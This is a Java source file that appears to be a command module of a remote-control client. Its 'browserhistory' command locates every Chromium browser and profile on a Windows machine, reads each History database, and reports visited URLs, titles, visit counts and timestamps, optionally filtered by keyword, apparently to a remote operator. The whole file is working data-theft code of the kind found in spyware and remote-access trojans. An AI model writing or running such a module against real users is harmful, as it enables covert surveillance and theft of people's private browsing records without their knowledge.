package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.sql.Connection;
import java.sql.ResultSet;
import java.sql.Statement;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.List;

public class ClientCommandBrowserHistory extends ClientCommand {

    public ClientCommandBrowserHistory() {
        super("browserhistory", "bhist");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (!System.getProperty("os.name").toLowerCase().contains("win")) {
            msg("> Disponível apenas no Windows.");
            return;
        }

        int limit = 50;
        String search = null;
        if (!input.isEmpty()) {
            try {
                limit = Integer.parseInt(input.trim());
            } catch (NumberFormatException e) {
                search = input.trim().toLowerCase();
            }
        }

        msg("> Extraindo histórico de navegação" + (search != null ? " (busca: " + search + ")" : "") + "...\n");

        List<ClientBrowserUtils.BrowserProfile> browsers = ClientBrowserUtils.findChromiumBrowsers();
        if (browsers.isEmpty()) {
            msg("Nenhum navegador Chromium encontrado.");
            return;
        }

        int totalEntries = 0;

        for (ClientBrowserUtils.BrowserProfile browser : browsers) {
            List<String> profiles = ClientBrowserUtils.findProfiles(browser.userDataPath);

            for (String profile : profiles) {
                String profilePath = profile.isEmpty() ? browser.userDataPath : browser.userDataPath + "\\" + profile;
                String historyPath = profilePath + "\\History";

                Connection conn = ClientBrowserUtils.connectDb(historyPath);
                if (conn == null) continue;

                Statement stmt = null;
                ResultSet rs = null;
                try {
                    stmt = conn.createStatement();
                    String query;
                    if (search != null) {
                        query = "SELECT url, title, visit_count, last_visit_time FROM urls " +
                                "WHERE lower(url) LIKE '%" + search.replace("'", "''") + "%' " +
                                "OR lower(title) LIKE '%" + search.replace("'", "''") + "%' " +
                                "ORDER BY last_visit_time DESC LIMIT " + limit;
                    } else {
                        query = "SELECT url, title, visit_count, last_visit_time FROM urls " +
                                "ORDER BY last_visit_time DESC LIMIT " + limit;
                    }

                    rs = stmt.executeQuery(query);

                    StringBuilder sb = new StringBuilder();
                    sb.append("=== ").append(browser.name);
                    if (!profile.isEmpty()) sb.append(" [").append(profile).append("]");
                    sb.append(" ===\n");

                    int count = 0;
                    while (rs.next()) {
                        String url = rs.getString("url");
                        String title = rs.getString("title");
                        int visits = rs.getInt("visit_count");
                        long chromeTime = rs.getLong("last_visit_time");

                        String dateStr = chromeTimeToDate(chromeTime);

                        if (title == null || title.isEmpty()) title = "(sem título)";
                        sb.append("  [").append(dateStr).append("] ");
                        sb.append(truncate(title, 50)).append("\n");
                        sb.append("    ").append(truncate(url, 80));
                        sb.append(" (").append(visits).append("x)\n");
                        count++;
                    }

                    if (count > 0) {
                        sb.append("  Total: ").append(count).append(" entradas\n");
                        msg(sb.toString());
                        totalEntries += count;
                    }
                } catch (Exception e) {
                    msg("  Erro ao ler histórico " + browser.name + ": " + e.getMessage());
                } finally {
                    ClientBrowserUtils.closeQuietly(rs);
                    ClientBrowserUtils.closeQuietly(stmt);
                    ClientBrowserUtils.closeQuietly(conn);
                }
            }
        }

        msg("> Total: " + totalEntries + " entradas de histórico");
    }

    private String chromeTimeToDate(long chromeTimestamp) {
        if (chromeTimestamp == 0) return "Desconhecido";
        try {
            long epoch = (chromeTimestamp / 1000000L) - 11644473600L;
            return new SimpleDateFormat("dd/MM/yyyy HH:mm").format(new Date(epoch * 1000));
        } catch (Exception e) {
            return "?";
        }
    }

    private String truncate(String s, int max) {
        if (s == null) return "";
        return s.length() > max ? s.substring(0, max) + "..." : s;
    }
}
